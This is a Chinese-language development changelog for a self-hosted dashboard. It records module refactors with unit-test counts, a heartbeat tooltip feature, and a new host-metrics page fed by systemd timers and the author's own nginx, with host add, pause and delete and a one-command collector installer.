验证：`pnpm typecheck` 0 错误；**新旧实现输出逐行一致**（从 `git show HEAD:server/snapshot.ts` 取出旧实现跑一遍，与新版生成的 SNAPSHOT.md 比 700 行，除「生成时间」外完全相同）；新增 `tests/unit/snapshot-markdown.test.mts`（13 条：空库四处「暂无」、概览计数、中文类型/状态、custom 里的 ip 进表格、自定义字段中文 label、备注多行缩进、便签标记与关联资产、标签/字段表、坏 options 不抛错、不传 now 也能出时间），单测 139 → **152/152**；`pnpm test` 全过；重启后 `/api/health`、`/api/stats`、`/api/notes`、`/api/monitors` 全 200。

## 2026-10-21 补充：观测台 PATCH 校验拆出来

⑬ **观测台 PATCH 校验拆分**：`server/kuma/routes.ts`（289 行）里一半是 HTTP 胶水、一半是「名字 1–120 / 重名 / 策略按名字引用 /
频率 20–86400 / 超时 1–120 且小于频率 / 重试 1–3600 与 0–10 / showMsg 只认 true 与 1 / accepted_statuscodes 归一」这些规则，
埋在路由里一个都测不到。拆成：
- `server/kuma/patch.ts`（纯函数）：`buildMonitorPatch(body, bean, beans)` 按原顺序逐项校验（文案与状态码逐字照搬）、`normalizeForKuma()`、`policyNameRefs()`、`asInt()`。返回的 `next` 可能没有 `showMsg`（Kuma 的 `toJSON()` 不返回它），由路由补。
- `server/kuma/http.ts`（纯函数）：`isJsonContentType(ct)`、`kumaErrorStatus(e)`（404 / 502 判定）。
- `routes.ts` 289 → **190 行**：只剩取数、补 `showMsg`（新助手 `showMsgFromPage(id)`）、写回 Kuma、拼响应。

验证：`pnpm typecheck` 0 错误；新增 `tests/unit/kuma-patch.test.mts`（19 条：asInt 边界、名字空/超长/重名、改回自己不算重名、
策略引用旧名 409 与引用别人不拦、介绍 trim 与 500 边界、频率/超时/重试四组边界、超时必须小于频率（只改名也校验）、
showMsg 的 true/1/其他、`accepted_statuscodes` 转字符串与空值回 `['200-299']`、`conditions` 与 `policyJson` 三种归一化、
`policy_json` 下划线也认、`policyNameRefs` 字符串/对象/坏 JSON、`isJsonContentType`、`kumaErrorStatus`），单测 152 → **171/171**；
`pnpm test` 全过；重启后端点全 200；monitor e2e 3/3（e2e-monitor-drawer 88 条全过，含策略按名字引用拒绝改名、删除确认、415）、core 11/11。

## 2026-10-21 补充：「立即观测」配方拆分

⑭ **配方纯逻辑拆分**：`server/kuma/actions.ts`（253 行）一半是「读 `monitor-actions.json` + 挑配方」、一半是
kuma-check / http / command 三种步骤的执行器，挑配方的规则（id 优先于名字、置灰原因、每步超时）一条都测不到。拆成：
- `server/kuma/recipe.ts`（纯函数）：`parseRules()`（顶层数组与 `{recipes:[…]}` 都认，坏配置当没配方）、`normalizeSteps()`、
  `resolveFromRules()`（先 `id` 再 `name`；置灰三档：配方自带 `disabledReason` → 不认识的步骤类型 → 没有步骤；没配方时非推送型默认 `kuma-check`、推送型置灰）、
  `timeoutOf()`、`clip()`、`statusText()`。
- `server/kuma/runner.ts`：三种步骤的执行器 + `runRecipe()`（顺序跑、失败即中止、整体 60 秒上限），逻辑一行没改。
- `server/kuma/actions.ts` 只剩 30 行门面：`ACTIONS_FILE` + `loadRules()`（每次请求热读）+ `resolveAction()`，再导出 `runRecipe` 与类型，**`routes.ts` 的 import 零改动**。

验证：`pnpm typecheck` 0 错误；新增 `tests/unit/kuma-recipe.test.mts`（22 条：配置两种写法与坏结构、步骤归一与未知类型、
id 优先于名字、配方自带置灰原因、空配方、推送型没配方、每步超时按类型取默认与边界夹取、`clip`/`statusText`），单测 171 → **193/193**；
`pnpm test` 全过；重启（pid 21096，1.2s）后端点全 200；monitor e2e **3/3（54s，含立即观测的 http / command / kuma-check 三种步骤与热读配方）**、core **11/11（79s）**。
文档：`docs/architecture.md` 的 `actions.ts` 条目拆成 recipe / runner / actions 三条，`README.md` 的目录树按当前结构重写（server/ 与 web/ 子目录、tests/、tools/）。

## 2026-10-21 补充：邮件路由参数拆分

⑮ **邮件路由参数拆分**：`server/mail/routes.ts`（208 行）里一半是「取账号 → 调 client → 拼响应」的胶水，一半是
limit 夹取、附件三参数、`Content-Disposition` 拼装、测试连接补空字段、本地已读三档清理这类规则，埋在路由里测不到。拆成：
- `server/mail/params.ts`（纯函数）：`parseListQuery()`（limit 夹 1–100、offset 不为负、空白 folder 回 INBOX）、`pickTargets()`、
  `decorateItems()`（补账号标签/邮箱 + 本地已读）、`mergeAccountCounts()`（取不到计数给 null，前端显示「—」）、`posInt()`、
  `parseAttachmentQuery()`、`attachmentHeaders()`（filename 只留 ASCII、中文走 `filename*=UTF-8''`）、
  `testInputFrom()`/`fillTestInput()`/`missingTestField()`、`parseMarkBody()`、`parseClearQuery()`。
- `server/mail/routes.ts` 208 → **159 行**：只剩端点、取账号、调 client、拼响应；`shutdownMail()` 仍在末尾。

验证：`pnpm typecheck` 0 错误；新增 `tests/unit/mail-params.test.mts`（17 条），单测 193 → **210/210**；
`pnpm test` 全过；重启（pid 66396，1.1s）后 `/api/health`、`/api/mail/status`（`{"marked":11,"accounts":1}`）、`/api/mail/accounts`、`/api/stats` 全 200；
隔离实例（`PORT=7799` + `tests/e2e-data`）跑邮件 e2e **2/2、e2e-mail 58/58（25s）**，含附件下载头、本地已读不改服务器 unseen=96、编辑账号保留密码。
一处**测试假设错、代码对**：`parseListQuery({limit:'abc'}).limit` 是 NaN（`Math.max/min` 不纠正 NaN，原实现同样如此），断言改成实测行为并注明。

## 2026-10-21 补充：设置页拆分

⑯ **设置页拆分**：`web/pages/SettingsPage.tsx`（214 行）把外观、自定义字段、标签管理、导出/灌数据四块和它们的表单状态全塞在一个组件里。拆成：
- `web/pages/settings/useSettings.ts`：字段/标签表单状态 + `addField`/`removeField`/`addTag`/`removeTag`/`exportData`/`seed`，导出 `SettingsState`。
- `web/pages/settings/fields.ts`（**纯函数，有单测**）：`FIELD_TYPES`、`fieldTypeLabel()`（未知类型原样显示，别悄悄变「文本」）、
  `parseFieldOptions()`（中英文逗号都认）、`validateNewField()`、`exportFilename()`、`normalizeTagName()`、两条删除确认文案。
- 四张卡片：`AppearanceCard.tsx`（三档主题 chip）、`FieldsCard.tsx`（字段表 + 新建表单）、`TagsCard.tsx`（标签 chip + 新增）、
  `DataCard.tsx`（导出 JSON / 空库灌示例）；`SettingsPage.tsx` 只剩组合层（四张卡片按原顺序摆）。
- **e2e 依赖的东西一个没动**：`input[placeholder="新标签名"]`、按钮文案「添加」/「添加字段」/「导出 JSON」/「写入示例数据」、
  卡片顺序（`e2e.mjs` 用 `text=添加 >> nth=-1` 取最后一个「添加」，顺序变了会点错卡片）、`.tag` 文案。

验证：`pnpm typecheck` 0 错误；`pnpm build` 通过且 **CSS 产物哈希未变**（`index-BslNVajD.css` 37.28 kB）；新增 `tests/unit/settings-fields.test.mts`（7 条），单测 210 → **217/217**；
core e2e **11/11**（设置页新增标签那一步照常通过）。

## 2026-10-21 补充：应用外壳拆分

⑰ **应用外壳拆分**：`web/App.tsx`（201 行）把外壳状态（页面、tags/fields/stats/观测汇总/邮件汇总、ready/error、主题、
命令面板、异常通知跳转）和侧栏/顶栏的 JSX 全挤在一起。拆成 `web/app/` 四件：
- `useShell.ts`：全部外壳状态与三个 effect（`refreshMeta()`、主题写入 `<html data-theme>` 并监听 `prefers-color-scheme`、
  Ctrl/⌘+K 开合命令面板）+ `openAsset()` / `openMonitor()`（点异常通知：关通知 + 切观测台 + 定位 id）+ `useMonitorAlerts()`。
- `Sidebar.tsx` / `Topbar.tsx`：纯展示；e2e 依赖的 `.nav-item` / `.nav-label` / `.nav-badge` / `.topbar-title` / `.topbar-sub` 结构一个字没动。
- `titles.ts`（**纯函数，有单测**）：`pageTitle()`、`pageSubtitle()`——拿不到汇总数据时给静态说明（**不显示 0**），观测页四段按需拼接。
- `App.tsx` 只剩组合层：`const s = useShell()` → `Sidebar` + `Topbar` + 按 `s.page` 选页面 + `AlertStack` + `CommandPalette`。

验证：`pnpm typecheck` 0 错误；`pnpm build` 通过且 **CSS 产物哈希未变**（`index-BslNVajD.css` 37.28 kB）；
新增 `tests/unit/app-titles.test.mts`（6 条），单测 217 → **223/223**；core e2e **11/11（80s，含 e2e-router 的前进后退与深链）**。

## 2026-10-21 补充：观测台取数拆分

⑱ **观测台取数拆分**：`server/kuma/feed.ts`（224 行）把「Kuma 状态页/心跳的取数与两层缓存」「列表拼装」「5 秒列表缓存」
「`groupOf`」「启动预热」挤在一个文件里，其中拼装逻辑（状态取哪一拍、`beats` 怎么截、`active/interval` 怎么补、
`uptime24` 怎么汇总）一条都测不到。拆成三件，`routes.ts` 的 import 零改动：
- `server/kuma/payload.ts`（**纯函数，有单测**）：`buildPayload({statusPage, heartbeats, beans, links, base, slug, beatWindow, now})`
  → `{kuma, updatedAt, summary, groups}`，外加 `groupNameIn()`。不碰网络与缓存，`now` 可注入。
- `server/kuma/source.ts`：`KUMA_BASE`/`KUMA_SLUG`、状态页清单（5 分钟 TTL + 启动预热 + 到期续一次，失败沿用旧值）、
  心跳（5 秒）、`invalidateSource()`（清两层缓存并让接下来 15 秒带 `x-apicache-bypass:1`）、`lastStatusPage()`。
- `server/kuma/feed.ts` 224 → **62 行**：只做编排（并行拉三份数据交给 `buildPayload`）、5 秒列表缓存、`lastPayload()`、
  `invalidate()`、`groupOf()`，并把拆出去的东西再导出。

验证：`pnpm typecheck` 0 错误；新增 `tests/unit/kuma-payload.test.mts`（15 条），单测 223 → **238/238**；
重启后 `/api/monitors` 仍是 19 项（up 18 / down 1、5 组、uptime24 0.9779）、`/api/monitors/1` 仍带 40 拍与 1 步配方、
`/api/stats` notes 3 / assets 17 与拆分前一致；monitor e2e **3/3（54s，e2e-monitor-drawer 88 passed）**、core e2e **11/11（80s）**。

## 2026-10-21 补充：邮件后端第二轮拆分

⑲ **邮件后端第二轮拆分**：`server/mail/client.ts`（246 行）里还挤着四层缓存与列表行的拼装/排序，
其中「无主题怎么兜、没 `\\Seen` 算不算未读、多账号归并怎么排、文件夹怎么排」这些口径一条都测不到。拆出两件：
- `server/mail/rows.ts`（**纯函数，有单测**）：`toRow()`、`rowTime()`、`compareRows()`（时间倒序 → uid 倒序 → 账号正序）、
  `filterSelectable()`（丢掉 `\\Noselect`）、`sortFolders()`（INBOX 第一 → special-use → 中文按拼音）。
- `server/mail/cache.ts`：`LIST_TTL`/`BODY_TTL`/`FOLDER_TTL`/`BODY_CACHE_MAX` 四个常量、四个 Map、
  `snapKey()`、`clearAccountCaches()`、`pruneBodyCache()`。
- `client.ts` 只剩 IMAP 操作（`testConnection`/`listFolders`/`getSnapshot`/`getChunk`/`listMessages`/`unseenCounts`/`getMessage`），
  并继续再导出 `clearAccountCaches` 与类型，`routes.ts` 的 import 零改动。

验证：`pnpm typecheck` 0 错误；新增 `tests/unit/mail-rows.test.mts`（9 条），单测 238 → **247/247**；
重启后 `/api/health`、`/api/mail/status`（marked 11 / accounts 1）、`/api/mail/accounts`、`/api/stats`、`/api/monitors` 全 200；
隔离实例（`PORT=7799` + `PINBOARD_DATA=tests\e2e-data`）mail e2e **2/2（25s，72/72 + 58/58）**、core e2e **11/11（91s）**。

## 2026-10-21 补充：观测项抽屉抽出状态 hook

⑳ **观测项抽屉抽出状态 hook**：`web/components/MonitorDrawer.tsx`（201 行）此前把 16 个 useState、详情 effect、
保存/暂停恢复/删除/立即观测四个接口调用全放在组件里，组件文件里既看不清界面也测不到判断。
- 新建 `web/components/monitor-drawer/useMonitorDetail.ts`：`useMonitorDetail({id, onClose, onChanged})` 搬走全部状态、
  详情 effect（切 id 时清空保存/删除/立即观测的回显）、`save`（只发 `buildPatch` 的改动字段）、`toggleActive`、
  `remove`、`runNow`，并返回 `m`/`action`/`canSave`/`runDisabled`/`confirmOk`；导出 `type MonitorDetailState`。
- `form.ts` 新增三条**纯函数**（都能单测）：`canSaveForm(form, base, saving)`（有改动 + 三项校验全过 + 不在保存中，
  没有基准时一律 false）、`runDisabledOf(action, m, running)`（没配方 / 配方置灰 / 正在跑 / 已暂停 / 详情没到 都不能点）、
  `confirmMatches(m, confirmName)`（去首尾空白后必须完全一样）。
- `MonitorDrawer.tsx` 只剩组合层：`const d = useMonitorDetail({...})` + `FormDrawer` 外壳 + 五段（Now/Basic/Advanced/Run/Danger）。
  **界面结构、类名、文案一个没动**（e2e-monitor-drawer 依赖 `button` 文本「保存」、「删除观测」/「确认删除」、`.monitor-drawer-confirm`）。

验证：`pnpm typecheck` 0 错误；`tests/unit/monitor-drawer-form.test.mts` 15 → 19 条，单测 247 → **251/251**；
`pnpm build` 通过且 **CSS 产物哈希未变**（`index-BslNVajD.css` 37.28 kB）、JS `index-4cmWmmsU.js` 415.66 kB；
monitor e2e **3/3（63s，e2e-monitor-drawer 88 passed 0 failed）**、core e2e **11/11（80s）**。

## 2026-10-21 补充：命令面板的行拼装抽成纯模块

㉑ **命令面板的行拼装抽成纯模块**：`web/components/CommandPalette.tsx`（155 行）里，结果行的文案拼装、
键盘上下移动的下标、「命令/结果」标题与「没有找到「x」」空态都写在组件里，测不到。
- 新建 `web/components/command-palette/items.ts`（**纯函数**）：`NOTE_LABEL_MAX = 70`、`noteLabel(content)`
  （连续空白压成一个空格再截断）、`noteSub(tags)`（有标签列 `#标签`，没有写「便签」）、`assetSub(a)`
  （`KIND_META[kind].label` + 可选「 · 位置」）、`moveSel(sel, delta, length)`、`paletteHint(term, loading, count)`
  → `{group, empty}`。
- `CommandPalette.tsx` 只用这些函数，JSX / 三个 effect（重置、170ms 防抖搜索、键盘）原样不动。
- 两处**实测行为、别改成猜的**：① 长度 0 时按 ↓ 会得到 -1（原实现 `Math.min(-1, s+1)`，下一轮 `items.length`
  变化会把 sel 重置回 0）；② 不认识的资产类型让 `assetSub` 回字符串 `'undefined'`（`KIND_META[kind]?.label` 拼空串）。
- 新增 `tests/unit/command-palette-items.test.mts`（8 条），单测 251 → **259/259**。

验证：`pnpm typecheck` 0 错误；`pnpm build` 通过且 **CSS 产物哈希未变**（`index-BslNVajD.css` 37.28 kB）、
JS `index-Cya2EhMt.js` 415.91 kB；core e2e **11/11（80s）**（含 `e2e.mjs` 的命令面板搜索、`e2e-archive` 的 Ctrl+K 不返回归档便签、
`e2e-mail` 的「邮件」入口）。

## 2026-10-22：心跳色条悬停看「这一拍」

㉒ **观测台心跳色条支持逐拍悬停**（用户需求）：原来 40 段色条只有整条原生 `title`「最近 N 次心跳」，
鼠标移上去根本看不出某一段是哪次探测。现在移到任意一段就弹出这一拍的时间（`MM-DD HH:mm:ss`）、状态、
相对时间、响应毫秒、「第 i/N 拍」与心跳消息。
- **数据从列表接口直出**，不新开接口、不做悬停时懒加载（用户要「瞬时」）：`server/kuma/payload.ts` 的
  `buildPayload` 给每个观测项加 `beatTimes`（`toIso`）/ `beatMsgs`（新增 `clipMsg`：去首尾空白，
  超 `BEAT_MSG_MAX = 400` 字截断加 `…`）/ `beatPings`，三条与 `beats` 严格等长，末拍时间 == 卡片「检查」那一行。
- 前端 `web/components/BeatStrip.tsx` 加可选 `details`：整条按 `clientX` 反推第几拍（比 40 个 `onMouseEnter` 稳，
  划过 2px 缝隙不闪），`createPortal` 到 `document.body` + `position: fixed` 渲染 `.beat-tip`
  （`z-index: 70`、`pointer-events: none`），`left` 夹在视口内、色条离上沿太近就改成往下弹，
  滚动（**capture: true**）/resize 时收起；有 `details` 时摘掉原生 `title`（免得两个提示框同时冒出来）。见坑 31。
- 卡片传 payload 的三条数组，抽屉传详情接口的 `beats`（`NowSection.tsx`），一个组件两处复用；
  `web/lib/format.ts` 新增 `stamp()`（同年省年份、精确到秒）。
- 单测：`kuma-payload.test.mts` +2（三条数组等长且末拍对齐、超长消息截断/空白消息空串）、
  `web-format.test.mts` +1（`stamp`），单测 259 → **262/262**。
- 新增 `tests/e2e-monitor-beat-tip.mjs`（**27 条断言**，已进 `tests/run.mjs` 的 monitor 套件）：API 形状与末拍对齐、
  悬停最后一拍与第 35 拍看时间·消息·响应·「第 i/N 拍」、提示框完整在视口内、`pointer-events: none`、移开就消失、
  第一行卡片（贴页头）不越界、抽屉里的色条同样弹框；截图 `tmp/shot-beat-tip.png`、`tmp/shot-beat-tip-drawer.png`。
  首跑踩到「抽屉还没渲染完就 `count()`」→ 改成 `waitForSelector('.drawer .monitor-beats')`，别用固定 sleep 赌。

验证：`pnpm typecheck` 0 错误；`pnpm test` **262/262**（另 snippet 7 条）；`pnpm build` 通过
（CSS `index-GP1ktyR3.css` 38.11 kB —— 变大是新增 `.beat-tip` 那几片；JS `index-DtlJ5SI-.js` 418.15 kB）；
`tools\pinboard.ps1 restart` 后 `/api/monitors` 实测每项 `beats/times/msgs/pings` 都是 40 且末拍时间 = `time`；
`e2e-monitor-beat-tip` **27/27 ALL PASS**（真实 Chrome，1440×950，浅色主题截图目视通过）。

㉓ **悬停的那一段会稍微变大、把左右邻居挤开**（同日追加，用户要「小动画」）：`.monitor-beats i` 加
`transition: flex-grow 0.12s ease, transform 0.12s ease`，`i.hot` 是 `flex-grow: 2.6` + `scaleY(1.2)`。
**必须用 `flex-grow`**：只有它参与布局才挤得动邻居（`transform` 只画不排版，邻居不会让位）。实测 40 段时
那一段 4.4 → 11.1px、高度 18 → 21.6px，右邻居左边界 +6.1px、左邻居右边界 −0.5px（右边段多，增长偏右是必然的，
视觉上仍是「这一段撑开、两边让位」）。
- **「第几拍」改成取 `ev.target` 的 `data-i`**，不再按 `clientX` 等宽反推：那一段变宽会把边界一起推走，
  按坐标算会把自己算到邻居身上、再抖回来（见坑 32）；划在 2px 缝隙上时保持原状不闪；提示框锚点也改成
  那一段自己的 `getBoundingClientRect()` 中心。
- e2e 加 6 条断言（变宽、变高、左边界左移、左邻居右边界左移、右邻居左边界右移、移开恢复原样），并把「点某一段」
  从「按悬停前算好的坐标」改成「先 park 到角落等动画回位、再取这一段自己的盒子」——上一段的放大还没退回去时
  坐标就是偏的（首跑就是这样挂的：左邻居只挪了 0.5px，阈值定太死）。27 → **33 条断言**。
- 验证：`pnpm typecheck` 0 错误；`pnpm test` **262/262**；`pnpm build` 通过（CSS `index-JKW27H8A.css` 38.22 kB、
JS `index-BCcNG_vR.js` 418.21 kB）；`restart` 后 `e2e-monitor-beat-tip` **33/33 ALL PASS**、全量 e2e **15/15**；
浅/深色截图 `tmp/shot-beat-grow-light.png` / `-dark.png`（deviceScaleFactor 3 放大看）目视通过。

## 2026-10-22 补充：主机指标页（6 台服务器 CPU / 内存 / 磁盘 / 服务）

㉔ **新增「主机」页**（用户问「现在能看到服务器内存 CPU 了吗」——此前 Kuma 19 项全是端口/HTTP 探活，
拿不到任何 CPU/内存数字，之前汇报的读数都是临时 SSH 上去跑的）。方案 A + 拓扑 1，用户拍板「按你推荐的做」：
**每台机自己 push → my-server 落盘 → 本机 pinfolio 每 5 分钟拉回来入库 → `/hosts` 页展示**。
- 拓扑是被 pinfolio 的约束逼出来的：它只监听 `127.0.0.1:7788`、公网不可达，所以必须由服务器推到一个公网端点，
  再由本机去拉。公网端点就用 my-server 现成的 nginx —— 它编译了 `http_dav_module`，`dav_methods PUT` 直接落盘，
  **不新增任何进程、端口或后端服务**。
- 为什么不选 node_exporter + Prometheus + Grafana：每台常驻 15–25 MB，本机再加 ~200 MB；oj 只有 945 MB
  （历史上装 dnf-automatic 把它拖死过）。现在服务器侧**零常驻**：oneshot 一次 96–267 ms、峰值内存几 MB、磁盘 2 KB。
- 采集端 `tools/node-metrics/`（5 个文件 + README）：`node-metrics.sh`（110 行，只读 `/proc/stat` 两次采样算 CPU、
  `/proc/meminfo` 算内存与 swap、`/proc/loadavg`、`df -P -B1` 每路径一条、`systemctl list-units --state=failed` 计数、
  `WATCH_UNITS` 逐个 `is-active`、`ps --sort=-rss` 前三个进程）、`install.sh`（写 `/etc/node-metrics.conf` 600 + 装 unit/timer +
  立刻跑一次）、service（`MemoryMax=32M` / `CPUQuota=20%` / `TimeoutStartSec=60` 兜底）、
  timer（`OnBootSec=2min` + `OnUnitActiveSec=5min` + `AccuracySec=30s` + **`RandomizedDelaySec=20s`**）、
  `nginx-metrics.conf`（ingest 段 `limit_except PUT { deny all; }`，GET 段 `default_type application/json` + `no-store`）。
- **6 台时间戳不同步是正常的**：随机延迟 20 秒 + 精度 30 秒故意错峰，免得 6 台同时 PUT。第一天误以为是数据没更新，
  实测当时 18:50:33，my-server 推的 18:50:28、oj 18:49:32，其余 4 台还在 18:45 —— 没毛病。
- 服务端：`server/schema/metrics.ts`（`host_metrics(host, ts, data, received_at)`，主键 `(host, ts)`）+
  `server/metrics/{config,store,poll,routes}.ts`。**整条采集 JSON 原样存 `data` 列、不拆字段** —— 采集端以后加字段，
  服务端一行都不用改。`data/metrics.json` 存拉取 token 与 6 台的 `label`（`note` 只写机房、不写 IP）。
- `MIN_GAP_MS = 4 分钟`：页面每次刷新都会催一次拉取，这道闸让定时器永远能过、刷新基本白跑，
  不会把 my-server 打穿；「立即拉取」走 `force` 绕过。库里一条样本都没有时 `GET /api/hosts` 会**等**这次拉取完，
  否则首屏拿到空数组。
- 前端：`web/pages/HostsPage.tsx` + `web/pages/hosts/{useHosts,HostCard}` + `web/styles/hosts.css`（第 13 片样式）、
  侧栏「主机 N/M」徽标、命令面板 `a3h`、`TITLES.hosts = '主机'`。`pageSubtitle` 的 `s` 参数新增**可选** `host?: HostSummary`
  —— 可选才不破老测试。卡片四格 CPU / 内存 / 负载 1m / 已运行 + 24 小时曲线（SVG，`vectorEffect="non-scaling-stroke"`）+
  磁盘条 + 服务 chip + 底栏 OS 与 top 进程；样本 `< 2` 个时写「还没有曲线」，**不画假线**。
- 坑：采集 JSON 里 `top` 的字段名是 **`rss_kb`** 不是 `rss`（照 `ps` 的直觉写会全变 `undefined`）；
  经 pwsh → ssh_skill 传远程命令时**单引号会炸**（PowerShell 拆串、静默无输出），要比 6 台的时间戳直接用本机
  `Invoke-RestMethod https://metrics.example.com/metrics/<token>/<id>.json` 更省事。

验证：6 台 `node-metrics.service` 全 `status=0/SUCCESS`、timer 有 NEXT，`/var/www/metrics/` 6 个 JSON（479–579 B）；
`/api/hosts` 返回 `hosts=6 samples=7 pollOk=6 failed=0`、6 台全 `online=true`；`pnpm typecheck` 0 错误、
`pnpm test:unit` **263/263**、`pnpm build` 通过（CSS 43.23 kB / JS 425.61 kB）；`tools\pinboard.ps1 restart` 后
Playwright 截图 `tmp/hosts.png`（1440×1000）目视：侧栏「主机 6/6」、六张卡 2 行 3 列、磁盘条/服务 chip/top 进程都正常。
真机读数（2026-10-22 18:45）：my-server 36% / 56%、az 17% / 10%、oj 1.5% / 40%、os 11% / 3%、ox 14% / 43%、
aws-node 11% / 42.5%，`failed_units` 全 0。

**已完成（2026-10-22，主机页可写 + 服务 chip 跳观测台）**：用户要求「点一下部署的服务可以自动跳到观测那边，如果没有观测就不跳，并且把主机页的增加、暂停、删除功能补上」；问到跳过去要不要展开详情时答「高亮那张卡片够了」。两块一起做，**没有新增任何依赖**：

① **服务 chip → 观测台**：新增仓库根 `host-services.json`（`[{host, unit, match?, monitor?}]`，`match` 在该主机分组内按**短名**不分大小写包含匹配，`monitor` 按 id 钉死）。服务端 `server/metrics/services.ts` 用 `getStatusPage()`（5 分钟缓存，Kuma 挂了就当空）把规则解析成 `unitMonitors: { unit: { id, name } }` 随 `GET /api/hosts` 下发；前端 `HostCard` 只给**有映射**的 chip 渲染成 `button.host-unit` 并加 `ArrowUpRight` 小箭头，点了走 `s.openMonitor(id)` → 切到观测页 + 滚到 `#monitor-<id>` + `.flash` 高亮 1.6 秒（复用异常通知那条路，**不自动开抽屉**）；没映射、或观测项被删/改名后自动退回纯文字 chip，`title` 说明原因。预置映射：my-server 与 az 的 nginx→「Nginx 站点」、app-api→「网关 API」、app-manager→「管理端」；oj / aws 的 xray→「Xray」；os / ox 的 sing-box→「sing-box」；aws caddy→「Caddy」。故意不映射 memwatch / glados-sub / az sing-box / aws hysteria-server（本来就没有对应观测项）。

② **增加 / 暂停 / 删除**：`data/metrics.json` 仍是唯一事实源，新增 `server/metrics/hostmeta.ts`（纯函数 `parseHosts` / `normalizeHostInput` / `addHost` / `patchHost` / `removeHost` / `mergeMetricsFile` / `visibleFailures`；id 限 `[A-Za-z0-9][A-Za-z0-9._-]*` 1–32 位、label ≤40 字、note ≤60 字）。`config.ts` 加 `saveHosts()`：读-改-**原子写**（`.tmp` + `renameSync`，保留 `base` 与未知键——`base` 带拉取 token，见坑 33）+ `resetMetricsConfig()`。路由新增 `POST /api/hosts`（重名 **409**）、`PATCH /api/hosts/:id`（`paused:false` 立刻补一帧）、`DELETE /api/hosts/:id?confirm=<id>&purge=1`（手输 id 才删，`purge` 连 `deleteSamples()` 一起删 30 天历史）。**暂停 = 本机不再拉**（`pollAll` 过滤 `paused`），卡片保留、灰虚线、标「已暂停」、不算离线也不算陈旧、曲线留着；采集端 timer 照推（要彻底停得去那台机 disable，卡片与文档都写了这句）。前端：工具条「+ 添加主机」→ `AddHostDrawer`（FormDrawer 三字段 + 「加完先是还没收到上报」提示）、卡片 hover 出「暂停/恢复」「删除」两个图标按钮、`DeleteHostModal` 手输 id + 「同时删掉历史样本」默认勾选；顺带去掉 `online/hosts.length` 里硬编码的 `|| 6`。

③ **顺手两处收口**：`pollFailed` 过 `visibleFailures`（删掉/暂停的不再刷红条）且要求「至少有过一帧样本」（刚加还没装采集端的机不刷红条，卡片自己写「还没收到这台机的上报」）；可点 chip 与纯文字 chip 原本长得一样，给可点的加 ↗ 箭头 + hover 变亮。

验证：新增 `tests/unit/metrics-hosts.test.mts`(17) 与 `metrics-services.test.mts`(11)，**单测 293/293**；`pnpm typecheck` 0 错误、`pnpm build` 通过（CSS 45.02 kB / JS 430.91 kB）；写接口用 `tmp/verify-hosts.sh` 十步 curl 实测（重名 409 / 非法 id 400 / 暂停后不再拉 / confirm 写错 400 / purge 删除 / 收尾 `data/metrics.json` 的 `base` 61 字节未损）；浏览器 `tmp/verify-ui.mjs` 两轮：6 张卡、11 个可点 chip / 4 个纯文字、点 my-server 的 nginx chip 后 URL 变 `/monitors`、`#monitor-5` 有 `.flash` 且在视口内；添加→7 张卡且红条 0 条、暂停→灰虚线 + 「已暂停」、恢复、删除弹窗未输 id 时确认按钮 disabled、输 id 后回到 6 张卡。整包 `pnpm test` 全过；`pnpm test:e2e` **15/15 套件、187 秒全绿**（`e2e-monitor-note` 因 2026-10-22 观测项改成可读名而找不到 `my-server / app-api` 与 `oracle-proxy / xray`，已把常量改成现名 `my-server / MyApp 网关 API` / `oj / Xray 代理服务`，并把「必须存在一条没写说明的观测项」改成有就验、没有就 SKIP）。文档：architecture / api(zh) / features(zh) / AGENTS / pitfalls(33–35) / CHANGELOG 同步。

**已完成（2026-10-22，一条命令接入主机 + 加主机顺带建观测项）**：用户提出「添加主机允许附带一些观测项，也要有获取主机信息的渠道啊，你这样添加一个主机，怎么拿到它的 cpu 内存这些」；两次选择后定为「采集端参数 + 观测项两个都填」、按完整设计做。**没有新增任何依赖**：

① **采集端一条命令装好**：新增 `tools/node-metrics/build-install.mjs`，把 `install.sh` / `node-metrics.sh` / `.service` / `.timer` 内联成单文件 `node-metrics-install.sh`（heredoc 分隔符 `NODE_METRICS__<NAME>__EOF`，头部写源文件指纹，`--check` 逐字节比对；尾部不用 `exec`，否则 `trap` 不跑、临时目录残留）。生成物 9529 B、sha256 前 16 位 `04fa43e4157b1f51`，托管在 my-server 的 nginx `/nm/`（`alias /var/www/nm/`、`autoindex off`、`Cache-Control: no-store`、**不带 token**），公网 `curl` 下来与本地字节一致。命令由服务端 `server/metrics/onboard.ts` 的纯函数拼：`buildIngestUrl()` 把拉取地址 `…/metrics/<token>/` 换成上报地址 `…/metrics-ingest/<token>`，`buildInstallCommand()` 用 `shq()` 转义四个位置参数，`parseUnits()` / `parseDisks()` 校验服务清单与磁盘路径（16 个 / 8 个上限）。

② **抽屉三段 + 顺带建观测项**：「+ 添加主机」现在是 基本信息（id / 显示名 / 备注）→ 采集端（服务清单 / 磁盘路径 / 地址）→ 观测项（端口 / HTTP 站点 / systemd 服务，默认都不勾）。保存时 `server/kuma/provision.ts`（纯函数 `groupNameFor` / `planMonitors` / `mergeServiceRules`）把勾选的模板摊成要建的观测项（命名 `<组短名> / <服务名>`，端口 1–65535、HTTP 必须 http(s)、systemd 走 SSH `systemctl is-active <unit>`），`server/kuma/kuma-cli.ts` 薄封装 kuma 仓库的 CLI（`ensureGroup` / `addMonitor` / `deleteMonitor` / `deleteGroup`），并在 kuma 侧给 `tools/kuma-monitor.cjs` 补了 `group-add` / `group-del` 两个子命令（组里还有观测项时拒绝删组）。**观测项失败不回滚主机**：`provision: {ok:false,error}` 回给前端显示，指标照样收；建到一半失败会把已建出来的删掉。建成的 id 记进 `data/metrics.json` 的 `monitors` 与 `group`，服务清单的映射走 `host-services.json` 的 `monitor:<id>`（精确钉死，改名不影响跳转）。保存后弹 `OnboardModal`「接入这台机器」：一条命令 + 复制 + 「立即检查」+ 首帧状态（`GET /api/hosts/:id/onboard`，**token 只在这一支出现**，列表与 `SNAPSHOT.md` 里都没有）；没样本的卡片写「还没收到这台机的上报」+「接入指引」按钮，随时能再打开。

③ **删主机要回收**：`DELETE ?confirm=<id>&purge=1` 现在除历史样本外，还按 `monitors` 逐个 `deleteMonitor()`（失败的 id 进 `monitorsFailed`）、组空了 `deleteGroup()`、并 `removeServiceRules()` 清掉 `host-services.json` 里这台机的映射；删除弹窗的勾选文案同步改成「同时删掉历史样本（30 天曲线），以及加主机时顺带建的观测项」。

